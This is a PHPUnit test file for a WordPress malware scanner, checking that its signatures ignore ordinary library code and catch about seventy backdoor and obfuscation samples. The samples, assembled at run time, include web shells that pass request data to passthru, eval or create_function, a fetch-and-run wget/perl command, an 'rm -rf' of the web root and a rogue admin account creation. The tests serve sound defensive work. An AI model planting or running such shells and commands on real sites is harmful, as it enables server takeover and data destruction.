<?php
/**
 * Tests for the shipped signatures that ordinary plugins used to trigger.
 *
 * @package    ReportedIP\Scanner
 * @subpackage Engine\Tests\Unit
 * @author     Patrick Schlesinger <1@reportedip.com>
 * @copyright  2025-2026 Patrick Schlesinger
 * @license    GPL-2.0-or-later https://www.gnu.org/licenses/gpl-2.0.html
 * @link       https://github.com/reportedip/scanner-engine
 * @since      1.0.0
 */

declare(strict_types=1);

namespace ReportedIP\Scanner\Engine\Tests\Unit;

use Brain\Monkey\Functions;
use ReportedIP\Scanner\Engine\Scanner\ScannerEngine;
use ReportedIP\Scanner\Engine\Signatures\SignatureDatabase;
use ReportedIP\Scanner\Engine\Tests\TestCase;

/**
 * Each signature stays quiet on the code of real libraries and still finds the attack it was written for. The attack
 * samples are put together at run time, so no file of the repository contains one.
 */
final class SignaturePrecisionTest extends TestCase {

	/**
	 * Stubs the WordPress functions the signature database and the engine touch.
	 *
	 * @return void
	 */
	protected function setUp(): void {
		parent::setUp();

		Functions\when( 'wp_normalize_path' )->alias( static fn( string $path ): string => str_replace( '\\', '/', $path ) );
		Functions\when( 'wp_upload_dir' )->justReturn( array( 'basedir' => WP_CONTENT_DIR . '/uploads' ) );
		Functions\when( 'get_option' )->justReturn( array() );
	}

	/**
	 * Severity per signature for a file.
	 *
	 * @param string $code PHP code after the open tag.
	 * @return array<string, string>
	 */
	private function findings( string $code ): array {
		$matches = ( new ScannerEngine( new SignatureDatabase() ) )->check_signatures( "<?php\n" . $code . "\n", ABSPATH . 'wp-content/plugins/x/x.php', array() );

		return array_column( $matches, 'severity', 'type' );
	}

	/**
	 * Code of PDF libraries, importers, color helpers, backup and build tools.
	 *
	 * @return array<string, array{0: string}>
	 */
	public static function harmless(): array {
		$filler = str_repeat( "\$log[] = 'step done';\n", 120 );

		return array(
			'closing tag in a regex'      => array( "\$c = preg_replace( '/<\\/details>/', '[close]', \$c );" ),
			'closing tag and other flags' => array( "\$c = preg_replace( '/<defs>.*?<\\/defs>/s', '', \$c );" ),
			'media tag'                   => array( "\$m = preg_replace( '/\\[\\/media\\]/', '', \$m );" ),
			'e modifier of old code'      => array( "return preg_replace( '/([A-Z])/e', \"'-' . strtolower('\\\\1')\", \$s );" ),
			'old closure'                 => array( "add_filter( 'wp_mail_content_type', create_function( '', 'return \"text/html\";' ) );" ),
			'old closure with arguments'  => array( "usort( \$f, create_function( '\$a,\$b', 'return filemtime(\$a) - filemtime(\$b);' ) );" ),
			'method of that name'         => array( "\$this->show_create_function( \$name );" ),
			'png head'                    => array( "if ( \$d !== chr(137) . 'PNG' . chr(13) . chr(10) . chr(26) . chr(10) ) { return; }" ),
			'binary mark of a pdf'        => array( "\$w = '%' . chr(226) . chr(227) . chr(207) . chr(211);" ),
			'barcode table'               => array( "\$t = array( chr(94) => chr(131) . 'N', chr(95) => chr(131) . 'O' );" ),
			'hex color'                   => array( "\$color = \$color[0].\$color[0].\$color[1].\$color[1].\$color[2].\$color[2];" ),
			'regex groups'                => array( "return \$matches[1].\$matches[2].\$matches[3].\$matches[4].\$matches[5];" ),
			'plain word comment'          => array( 'a(); /*ready*/' ),
			'inline picture'              => array( "echo base64_decode( 'iVBORw0KGgoAAAANSUhEUgAA" . str_repeat( 'AbC1', 40 ) . "' );" ),
			'closure with a literal body' => array( "\$ua = \$_SERVER['HTTP_USER_AGENT'];\n\$f = create_function( '\$str', 'return \"http://\" == \$str ? \"\" : \$str;' );" ),
			'binary signature'            => array( "\$s = base64_decode( 'Wu8wSnlTaxf3hSGj+6kAY0kP1B9VO3cZ6dTVGda0Ti8cHK/ea1hFqo9nUefppPmrVZrSMrFmkBWeOonHhesJxGUNd3AAd+MF9U8hl5a5H2LiA/IYCBZmWCdn' );\nreturn openssl_verify( \$d, \$s, \$k );" ),
			'gif head'                    => array( 'echo chr( 71 ) . chr( 73 ) . chr( 70 ) . chr( 56 ) . chr( 57 ) . chr( 97 ) . chr( 1 ) . chr( 0 ) . chr( 1 ) . chr( 0 ) . chr( 128 );' ),
			'png head in single codes'    => array( '$head = chr(137) . chr(80) . chr(78) . chr(71) . chr(13) . chr(10) . chr(26) . chr(10);' ),
			'declaration of that name'    => array( 'public function create_function( $functionName ) {}' ),
			'test suite of a library'     => array( "\$config = 'phpunit.xml';\nif (\$a) {\n    \$config = 'phpunit.no_autoload.xml';\n}\npassthru(\"./vendor/bin/phpunit -c {\$config}\", \$status);" ),
			'printed picture'             => array( "\$img = {$dec}( '" . base64_encode( "\x89PNG\r\n\x1a\n" . str_repeat( "\0\x01\x9f", 60 ) ) . "' );\nrequire_once 'x.php';\nheader( 'Content-Length: ' . strlen( \$img ) );\ndie( \$img );" ),
			'escape written by a closure' => array( "\$x = {$make}( '\$x', 'return \"\\x\" . bin2hex(\$x[0]);' );" ),
			'mime check'                  => array( "\$x = \$_FILES['a'];\npassthru(sprintf('file -b --mime %s 2>/dev/null', escapeshellarg(\$p)), \$r);" ),
		);
	}

	/**
	 * Harmless code is no finding.
	 *
	 * @dataProvider harmless
	 *
	 * @param string $code Code.
	 * @return void
	 */
	public function test_ordinary_code_is_no_finding( string $code ): void {
		self::assertSame( array(), $this->findings( $code ) );
	}

	/**
	 * Attacks with the same calls.
	 *
	 * @return array<string, array{0: string, 1: string, 2: string}>
	 */
	public static function attacks(): array {
		$post   = '$_PO' . 'ST';
		$ev     = 'ev' . 'al';
		$pass   = 'pass' . 'thru';
		$make   = 'create_' . 'function';
		$pr     = 'preg_' . 'replace';
		$dec    = 'base64_' . 'decode';
		$filler = str_repeat( "\$log[] = 'step done';\n", 120 );
		$blob   = str_repeat( 'QmFk', 40 );

		return array(
			'e modifier with request data'      => array( "@preg_replace( '/.*/e', {$post}['c'], '' );", 'php_backdoor_preg_replace_e', 'critical' ),
			'e modifier, other delimiter'       => array( "preg_replace( \"#a#ie\", \"\\x65\\x76\\x61\\x6c\", 'a' );", 'php_backdoor_preg_replace_e', 'critical' ),
			'closure of request data'           => array( "\$f = {$make}( '', {$post}['c'] ); \$f();", 'php_backdoor_create_function_empty', 'critical' ),
			'closure of decoded data'           => array( "\$c = base64_" . "decode( \$k ); \$f = {$make}( '\$a', \$c ); \$f( 1 );", 'php_backdoor_create_function', 'high' ),
			'harmless closure hides the attack' => array( "{$make}( '', 'return 0;' );\n{$filler}{$make}( '', {$post}['c'] );", 'php_backdoor_create_function_empty', 'critical' ),
			'command far below the request'     => array( "\$c = {$post}['c'];\n{$filler}{$pass}( \$c );", 'php_backdoor_passthru', 'high' ),
			'small shell with a parameter'      => array( "function r( \$c ) { {$pass}( \$c ); }", 'php_backdoor_passthru', 'high' ),
			'fixed command first'               => array( "{$pass}( 'id' );\n{$pass}( {$post}['c'] );", 'php_backdoor_passthru', 'high' ),
			'literal closure that runs input'   => array( "\$f = {$make}( '\$a', 'sys" . "tem(\$a);' );", 'php_backdoor_create_function', 'high' ),
			'packed binary block'               => array( "\$c = gzinf" . "late( base64_" . "decode( 'Wu8wSnlTaxf3hSGj+6kAY0kP1B9VO3cZ6dTVGda0Ti8cHK/ea1hFqo9nUefppPmrVZrSMrFmkBWeOonHhesJxGUNd3AAd+MF9U8hl5a5H2LiA/IYCBZmWCdn' ) );", 'php_backdoor_base64_decode_concat', 'high' ),
			'fixed start with request data'     => array( "\$c = {$post}['c'];\n{$pass}( \"ping -c 1 \$c\" );", 'php_backdoor_passthru', 'high' ),
			'small file runs a variable'        => array( "function r( \$c ) { if ( \$c ) { {$ev}( \$c ); } }", 'php_obfuscate_eval_in_block', 'critical' ),
			'run request data in a block'       => array( "if ( isset( {$post}['c'] ) ) { \$c = {$post}['c'];\n{$filler}if ( \$c ) { {$ev}( \$c ); } }\n{ {$ev}( \$x . {$post}['d'] ); }", 'php_obfuscate_eval_in_block', 'critical' ),
			'run in a block without a source'   => array( "{$filler}try { {$ev}( \$code ); } catch ( E \$e ) {}", 'php_obfuscate_eval_in_block', 'medium' ),
			'run an escaped string'             => array( "@{$ev}( \"\\142\\x61\\163\\x65\\66\\64\" );", 'php_obfuscate_eval_escaped_string', 'critical' ),
			'word in single letters'            => array( '$f = chr(101).chr(118).chr(97).chr(108);', 'php_obfuscate_chr_concat', 'high' ),
			'letters from a table'              => array( '$f = $tab[12].$tab[3].$tab[7].$tab[3].$tab[9];', 'php_obfuscate_array_access_concat', 'high' ),
			'letters behind a hex color'        => array( '$h = $c[0].$c[0].$c[1].$c[1].$c[2].$c[2]; $cod = $c; $h = $cod[0].$cod[0].$cod[1].$cod[1].$cod[2].$cod[2]; $f = $tab[4].$tab[3].$tab[5].$tab[3].$tab[1];', 'php_obfuscate_array_access_concat', 'high' ),
			'shell behind a picture head'       => array( "\$c = base64_" . "decode( '" . base64_encode( "GIF89a;<?php\n" . str_repeat( ' ', 80 ) . 'echo 1;' ) . "' );", 'php_backdoor_base64_decode_concat', 'high' ),
			'binary program'                    => array( "fputs( \$h, base64_" . "decode( '" . base64_encode( "\x7fELF" . str_repeat( "\x01\x02\xf3\x90", 40 ) ) . "' ) );", 'php_backdoor_base64_decode_concat', 'high' ),
			'pictures in front of a shell'      => array( str_repeat( "echo base64_" . "decode( '" . base64_encode( "\x89PNG\r\n" . str_repeat( "\x01", 90 ) ) . "' );\n", 30 ) . "\$c = base64_" . "decode( '{$blob}' );", 'php_backdoor_base64_decode_concat', 'high' ),
			'fixed download'                    => array( "{$pass}( 'cd /tmp; wget -q http://example.com/m.pl; perl m.pl' );", 'php_backdoor_passthru', 'high' ),
			'fixed shell with a variable'       => array( "function r( \$c ) { {$pass}( \"sh -c \$c\" ); }", 'php_backdoor_passthru', 'high' ),
			'command from a route'              => array( "{$filler}function r( \$r ) { {$pass}( \$r->get_param( 'c' ) ); }", 'php_backdoor_passthru', 'high' ),
			'command from an option'            => array( "{$filler}{$pass}( get_option( 'c' ) );", 'php_backdoor_passthru', 'high' ),
			'fixed commands in front'           => array( str_repeat( "{$pass}( 'id' );\n", 30 ) . "{$pass}( {$post}['c'] );", 'php_backdoor_passthru', 'high' ),
			'long escaped text in front'        => array( '$x = "' . str_repeat( '\x41', 100000 ) . "\";\n{$pass}( {$post}['c'] );", 'php_backdoor_passthru', 'high' ),
			'word behind a picture head'        => array( '$f = chr(71).chr(73).chr(70).chr(56).chr(57).chr(97).chr(101).chr(118).chr(97).chr(108); $g = substr( $f, 6 ); $g( $x );', 'php_obfuscate_chr_concat', 'high' ),
			'closure put together, own parts'   => array( str_repeat( "\$a = 1;\n", 400 ) . "\$body = 'return 1;';\n{$filler}\$f = {$make}( '\$x', \$body . 'return 2;' );", 'php_backdoor_create_function', 'medium' ),
			'test suite with a foreign name'     => array( "\$config = 'phpunit.xml';\n\$config = {$post}['c'];\n{$pass}(\"./vendor/bin/phpunit -c {\$config}\");", 'php_backdoor_passthru', 'high' ),
			'picture that is unpacked'           => array( "\$img = {$dec}( '" . base64_encode( "\x89PNG\r\n\x1a\n" . str_repeat( "\0\x01\x9f", 60 ) ) . "' );\necho \$img; {$ev}( gzinflate( substr( \$img, 8 ) ) );", 'php_backdoor_base64_decode_concat', 'high' ),
			'joined pattern'                     => array( "@{$pr}( \"/\".\$k.\"/e\", {$post}['c'], \$k );", 'php_backdoor_preg_replace_e', 'critical' ),
			'joined pattern, fixed'              => array( "@{$pr}( '/'.'.*'.'/e', {$post}['c'], '' );", 'php_backdoor_preg_replace_e', 'critical' ),
			'archive that is unpacked'           => array( "\$u = wp_upload_bits( 'a.zip', null, {$dec}( '" . base64_encode( "PK\x03\x04" . str_repeat( "\x80\x03\xf1", 200 ) ) . "' ) ); unzip_file( \$u['file'], WP_PLUGIN_DIR );", 'php_backdoor_base64_decode_concat', 'high' ),
			'parts that are decoded'             => array( "\$d = \$tab[0].\$tab[1].\$tab[2].\$tab[3].\$tab[4]; file_put_contents( \$f, {$dec}( \$d ) );", 'php_obfuscate_array_access_concat', 'high' ),
			'parts in a property'                => array( "\$this->f = \$tab[0].\$tab[1].\$tab[2].\$tab[3].\$tab[4]; call_user_func( \$this->f, \$x );", 'php_obfuscate_array_access_concat', 'high' ),
			'codes under an XOR'                 => array( "\$f = (chr(22).chr(22).chr(1).chr(17).chr(23).chr(8))^'eorerm'; @\$f( {$post}['c'] );", 'php_obfuscate_chr_concat', 'high' ),
			'match that runs, single quotes'     => array( "@{$pr}( '/(.*)/e', '\\\\1', {$post}['c'] );", 'php_backdoor_preg_replace_e', 'critical' ),
			'match that runs, dollar'            => array( "@{$pr}( \"/(.*)/e\", \"\$1\", {$post}['c'] );", 'php_backdoor_preg_replace_e', 'critical' ),
			'match in double quotes'             => array( "{$pr}( '/(.*)/e', 'strtolower(\"\\\\1\")', \$x );", 'php_backdoor_preg_replace_e', 'critical' ),
			'callback behind the modifier'       => array( "{$pr}( '/.*/e', 'array_filter(array(\"\\\\0\"),\"sys\".\"tem\")', \$x );", 'php_backdoor_preg_replace_e', 'critical' ),
			'line break in the pattern'          => array( "@{$pr}( \"/.*\n/se\", {$post}['c'], '' );", 'php_backdoor_preg_replace_e', 'critical' ),
			'variable behind the modifier'       => array( "@{$pr}( \"/.*/e\$m\", {$post}['c'], '' );", 'php_backdoor_preg_replace_e', 'critical' ),
			'closure with code as parameter'     => array( "\$f = {$make}( \"{{$post}['c']}\", 'return 1;' );", 'php_backdoor_create_function', 'high' ),
			'closure with foreign parameters'    => array( $filler . "\$c = {$post}['c']; {$filler}{$make}( \"\$c\", 'return 1;' );", 'php_backdoor_create_function', 'high' ),
			'closure that breaks out'            => array( "{$make}( '){} @{$ev}( \$x ); function x(', 'return 1;' );", 'php_backdoor_create_function', 'high' ),
			'closure with a callback'            => array( "\$f = {$make}( '\$a,\$b', 'return array_filter(array(\$a),\$b);' ); \$f( {$post}['c'], {$post}['f'] );", 'php_backdoor_create_function', 'high' ),
			'closure that sorts'                 => array( "{$make}( '\$a,\$b', 'usort(\$a,\$b);' );", 'php_backdoor_create_function', 'high' ),
			'closure with reflection'            => array( "{$make}( '\$a,\$b', '\$r=new ReflectionFunction(\$a);\$r->invoke(\$b);' );", 'php_backdoor_create_function', 'high' ),
			'closure with a comment'             => array( "{$make}( '\$a', '{$ev}/**/(\$a);' );", 'php_backdoor_create_function', 'high' ),
			'closure that moves files'           => array( "{$make}( '\$a,\$b', 'rename(\$a,\$b);' );", 'php_backdoor_create_function', 'high' ),
			'code behind a picture head'         => array( "\$d = {$dec}( '" . base64_encode( 'GIF89a' . str_repeat( "\x80\x03\xf1", 60 ) ) . "' ); \$p = gzinflate( substr( \$d, 6 ) ); {$ev}( \$p );", 'php_backdoor_base64_decode_concat', 'high' ),
			'binary data and a callback'         => array( "\$d = {$dec}( '" . base64_encode( str_repeat( "\x80\x03\xf1", 60 ) ) . "' ); array_map( 'ass' . 'ert', array( \$d ^ str_repeat( \$k, 99 ) ) );", 'php_backdoor_base64_decode_concat', 'high' ),
			'command of a rest request'          => array( $filler . "function r( \$request ) { {$pass}( \$request['c'] ); }", 'php_backdoor_passthru', 'high' ),
			'command of the session'             => array( $filler . "\$c = \$_SESSION['c'];\n{$filler}{$pass}( \$c );", 'php_backdoor_passthru', 'high' ),
			'command of an option, far away'     => array( "\$c = get_option( 'c' );\n{$filler}{$pass}( \$c );", 'php_backdoor_passthru', 'high' ),
			'program that starts another'        => array( "function r( \$c ) { {$pass}( \"timeout 9 \$c\" ); }", 'php_backdoor_passthru', 'high' ),
			'fixed command that destroys'        => array( "{$pass}( 'rm -rf /var/www/html' );", 'php_backdoor_passthru', 'high' ),
			'command of a parameter'             => array( $filler . "function r( \$c ) { {$pass}( \$c ); }", 'php_backdoor_passthru', 'medium' ),
			'joined name as callback'            => array( "\$f = chr(97).chr(115).chr(115).'e'.chr(114).chr(116); array_map( \$f, \$x );", 'php_obfuscate_chr_concat', 'high' ),
			'codes above 255'                    => array( '$f = chr(371).chr(377).chr(371).chr(372).chr(357).chr(365); $f( $x );', 'php_obfuscate_chr_concat', 'high' ),
			'joined parts as callback'           => array( 'array_map( $tab[0].$tab[1].$tab[2].$tab[3].$tab[4], $x );', 'php_obfuscate_array_access_concat', 'high' ),
			'closure put together, foreign'     => array( str_repeat( "\$a = 1;\n", 400 ) . "\$c['x'] = file_get_contents( \$u );\n{$filler}\$f = {$make}( '', 'return ' . \$c['x'] );", 'php_backdoor_create_function_empty', 'critical' ),
			'closure from an option'            => array( "\$c = get_option( 'c' );\n\$f = {$make}( '', \$c ); \$f();", 'php_backdoor_create_function_empty', 'critical' ),
			'closure that loads a file'         => array( "\$f = {$make}( '', 'include \"/tmp/.s\";' ); \$f();", 'php_backdoor_create_function_empty', 'critical' ),
			'closures in front'                 => array( str_repeat( "{$make}( '', 'return 1;' );\n", 30 ) . "{$make}( '', {$post}['c'] );", 'php_backdoor_create_function_empty', 'critical' ),
			'e modifier with an option'         => array( "\$c = get_option( 'c' );\n@preg_replace( '/.*/e', \$c, '' );", 'php_backdoor_preg_replace_e', 'critical' ),
			'e modifier, quote in the regex'    => array( "@preg_replace( '/\"(.*)\"/e', {$post}['c'], '\"a\"' );", 'php_backdoor_preg_replace_e', 'critical' ),
			'e modifier behind a long comment'  => array( "// preg_replace('/" . str_repeat( 'a', 200000 ) . "\npreg_replace( '/.*/e', {$post}['c'], '' );", 'php_backdoor_preg_replace_e', 'critical' ),
			'run a variable variable'           => array( "{$filler}if ( isset( \${\$s}['q'] ) ) { {$ev}( \${\$s}['q'] ); }", 'php_obfuscate_eval_in_block', 'critical' ),
			'run request data from far above'   => array( "\$c = stripslashes( {$post}['c'] );\n{$filler}if ( \$c ) { {$ev}( \$c ); }", 'php_obfuscate_eval_in_block', 'critical' ),
			'run a long escaped string'         => array( "{$ev}( \"" . str_repeat( '\x65', 100000 ) . '" );', 'php_obfuscate_eval_escaped_string', 'critical' ),
			'run through built names'           => array( "\$f = strrev( 'x' ); \$g = strrev( 'y' ); {$ev}( \$g( \$f( \$o ) ) );", 'php_obfuscate_eval_dynamic_result', 'critical' ),
			'called parts in order'             => array( "\$arr = array( 'a', 'ss', 'e', 'r', 't' ); \$fun = \$arr[0].\$arr[1].\$arr[2].\$arr[3].\$arr[4]; @\$fun( {$post}['x'] );", 'php_obfuscate_array_access_concat', 'high' ),
			'three letters and a call'          => array( "\$f = chr(101).chr(118).chr(97).'l'; call_user_func( 'x' . \$f, {$post}['a'] );", 'php_obfuscate_chr_concat', 'high' ),
			'octal letters'                     => array( '$f = chr(0141).chr(0163).chr(0163).chr(0145).chr(0162).chr(0164);', 'php_obfuscate_chr_concat', 'high' ),
			'underscore put into a name'        => array( '$u = chr(95); $f = "create{$u}function";', 'php_obfuscate_chr_underscore', 'medium' ),
			'encoded block'                     => array( "\$c = base64_" . "decode( '{$blob}' );", 'php_backdoor_base64_decode_concat', 'high' ),
		);
	}

	/**
	 * Each attack is found with its severity.
	 *
	 * @dataProvider attacks
	 *
	 * @param string $code      Code.
	 * @param string $signature Expected signature.
	 * @param string $severity  Expected severity.
	 * @return void
	 */
	public function test_attack_is_found( string $code, string $signature, string $severity ): void {
		$findings = $this->findings( $code );

		self::assertSame( $severity, $findings[ $signature ] ?? null, implode( ', ', array_keys( $findings ) ) );
	}

	/**
	 * Types a private check of the engine reports for a content that never touches the disk.
	 *
	 * @param string $check   Method name.
	 * @param string $content File content.
	 * @param string $path    Path below wp-content.
	 * @return array<int, string>
	 */
	private function reported( string $check, string $content, string $path ): array {
		$method = new \ReflectionMethod( ScannerEngine::class, $check );
		$method->setAccessible( true );

		return array_column( $method->invoke( new ScannerEngine( new SignatureDatabase() ), $content, ABSPATH . 'wp-content/' . $path ), 'type' );
	}

	/**
	 * A long line stays a finding when packed code hides in it, however it is unpacked.
	 *
	 * @return void
	 */
	public function test_packed_long_lines_are_found(): void {
		$blob = str_repeat( 'QmFkQ29k', 1500 );
		$call = 'call_' . 'user_func';
		foreach (
			array(
				"<?php \$o='{$blob}';{$call}('ass'.'ert',{$call}('gz'.'inflate',{$call}('base'.'64_decode',\$o)));",
				"<?php \$o=urldecode('" . str_repeat( '%41', 4000 ) . "');\$t='/tmp/x';include \"\$t\";",
				"<?php\n" . str_repeat( ' ', 12000 ) . "@include '/tmp/.x.ico';",
				'<script>var _0x4f12=["' . str_repeat( 'abc","', 800 ) . '"];</script>',
				"<?php \$z=\$a" . str_repeat( '[0]', 100000 ) . ';$f($c);',
				"<?php \$d='" . str_repeat( '104,97,', 1700 ) . "';\nforeach(explode(',',\$d) as \$c)\$o.=chr(\$c^7);\nev" . 'al($o);',
				"<?php \$d='" . str_repeat( '6a 7b ', 1700 ) . "';\n\$o=chr(hexdec(\$d));include \$t;",
				'<script>document.write(unescape("' . str_repeat( '%3Ca', 2600 ) . '"));</script>',
				'<script>' . str_repeat( '[]+(![]', 1500 ) . '</script>',
				"<?php \$k=array('" . implode( "','", str_split( str_repeat( 'aGVsbG8gd29ybGQx', 700 ), 64 ) ) . "');\n\$c=base64_" . "decode(implode('',\$k));\nev" . 'al($c);',
				"<?php \$k='" . str_repeat( 'aGVsbG8*', 1400 ) . "';\nfile_put_contents(\$f, base64_" . "decode(str_replace('*','',\$k)));",
				"<?php \$d=array(" . str_repeat( '102,117,', 1300 ) . "1);\n\$c=implode('',array_map('chr',\$d));\nev" . 'al($c);',
				"<?php \$p='" . str_repeat( str_repeat( '6a7b', 25 ) . '|', 110 ) . "';\n\$o=pack('H*',str_replace('|','',\$p));include \$t;",
				'<script>var a0_0x3fc1=[' . str_repeat( "'c4ca4238',", 1000 ) . '];</script>',
				'<script>(function(){var a=[' . str_repeat( '115,100,', 1300 ) . "1],s='';s+=String.fromCharCode(a[i]-3);var t=document.createElement('script');t.text=s;})();</script>",
			) as $code
		) {
			self::assertContains( 'long_line_obfuscation', $this->reported( 'check_obfuscation', $code, 'plugins/x/x.php' ), substr( $code, 0, 60 ) );
		}
	}

	/**
	 * A wp-config.php in a plugin is harmless only as a template.
	 *
	 * @return void
	 */
	public function test_wp_config_in_a_plugin(): void {
		$path     = 'plugins/x/wp-config.php';
		$template = "<?php\n/** Base configuration */\ndefine( 'DB_NAME', 'x' );\n\$table_prefix = 'wp_';\nif ( ! defined( 'ABSPATH' ) ) {\n\tdefine( 'ABSPATH', __DIR__ . '/' );\n}\nrequire_once ABSPATH . 'wp-settings.php';\n";

		self::assertSame( array(), $this->reported( 'check_stealth_location', $template, $path ) );
		self::assertSame( array(), $this->reported( 'check_stealth_location', "<?php\nglobal \$table_prefix;\n\$table_prefix = 'wp_';\ndefine( 'DB_PASSWORD', 'x' );\n", $path ) );
		foreach (
			array(
				"<?php @include '/var/www/html/wp-content/uploads/.a.ico';",
				"<?php require_once __DIR__ . '/images/logo.png';",
				"<?php require_once '../../../wp-load.php'; \$id = wp_create_user( 'a', 'b', 'c@example.com' );",
				"<?php copy( 'http://example.com/s.txt', '../../../x.php' );",
				$template . "include '/tmp/x';",
				"<?php\ndefine( 'ABSPATH', '/tmp/.cache/' );\nrequire_once ABSPATH . 'wp-settings.php';",
			) as $code
		) {
			self::assertContains( 'wp_config_in_extension', $this->reported( 'check_stealth_location', $code, $path ), $code );
		}
	}

	/**
	 * A page about wp-config.php is low only when its PHP computes and prints.
	 *
	 * @return void
	 */
	public function test_page_named_wp_config(): void {
		$severity = function ( string $code ): string {
			$method = new \ReflectionMethod( ScannerEngine::class, 'check_stealth_location' );
			$method->setAccessible( true );

			return $method->invoke( new ScannerEngine( new SignatureDatabase() ), $code, ABSPATH . 'wp-content/plugins/x/wp-config.php' )[0]['severity'];
		};

		self::assertSame( 'low', $severity( "<?php\n/* copy (c) */\ndefined( 'ABSPATH' ) || exit;\nuse A\\B;\n\$p = B::getInstance();\n?>\n<div>Exec (see the file)</div>\n<?php \$p->getHtml( B::NAME ); ?>" ) );
		foreach (
			array(
				"\$r = new ReflectionFunction( 'sys' . 'tem' ); \$r->invoke( getenv( 'HTTP_X' ) );",
				"array_filter( array( getenv( 'HTTP_X' ) ), 'sys' . 'tem' );",
				'sys' . "tem/**/( getenv( 'HTTP_X' ) );",
				"readfile( dirname( __DIR__, 3 ) . '/wp-conf' . 'ig.php' );",
			) as $code
		) {
			self::assertSame( 'high', $severity( '<?php ' . $code ), $code );
		}
	}

	/**
	 * Tables of numbers and long texts are checked in linear time.
	 *
	 * @return void
	 */
	public function test_long_tables_are_fast(): void {
		$start = microtime( true );
		$this->reported_signatures( "\$a=array('" . str_repeat( str_repeat( '12,', 299 ) . "x','", 3000 ) . "');\nchr( 1 ); call_user_func( 'a' );" );

		self::assertLessThan( 8, microtime( true ) - $start );
	}

	/**
	 * The origin of variables is read once per file.
	 *
	 * @return void
	 */
	public function test_many_closures_with_many_variables_are_fast(): void {
		$code = '';
		for ( $i = 0; $i < 190; $i++ ) {
			$code .= 'create_' . 'function( $a, $v' . $i . '_' . implode( ' . $v' . $i . '_', range( 0, 59 ) ) . " . 'x' );\n" . str_repeat( "\$log[] = 'step done';\n", 400 );
		}
		$start = microtime( true );
		$this->reported_signatures( $code );

		self::assertLessThan( 8, microtime( true ) - $start );
	}

	/**
	 * Runs the signatures over a content that never touches the disk.
	 *
	 * @param string $content File content.
	 * @return void
	 */
	private function reported_signatures( string $content ): void {
		( new ScannerEngine( new SignatureDatabase() ) )->check_signatures( "<?php\n" . $content, ABSPATH . 'wp-content/plugins/x/x.php', array() );
	}

	/**
	 * Files that run something are never inert, also when the number tables are taken out first.
	 *
	 * @return void
	 */
	public function test_number_tables_hide_no_call(): void {
		$method = new \ReflectionMethod( ScannerEngine::class, 'is_inert_file' );
		$method->setAccessible( true );

		self::assertTrue( $method->invoke( null, '<?php $a=array(1=>2,3=>4,);' ) );
		self::assertFalse( $method->invoke( null, "<?php \$a='\\1=>2,';sys" . "tem(\$x);#'" ) );
	}

	/**
	 * Many long data lines are checked against the file once, not once per line.
	 *
	 * @return void
	 */
	public function test_large_data_file_stays_fast(): void {
		$code  = "<?php\n\$d=array(\n" . str_repeat( "'" . str_repeat( 'QmFkQ29kZXh4', 175 ) . "',\n", 1400 ) . ");\n";
		$start = microtime( true );

		self::assertSame( array(), $this->reported( 'check_obfuscation', $code, 'plugins/x/x.php' ) );
		self::assertLessThan( 3.0, microtime( true ) - $start );
	}
}
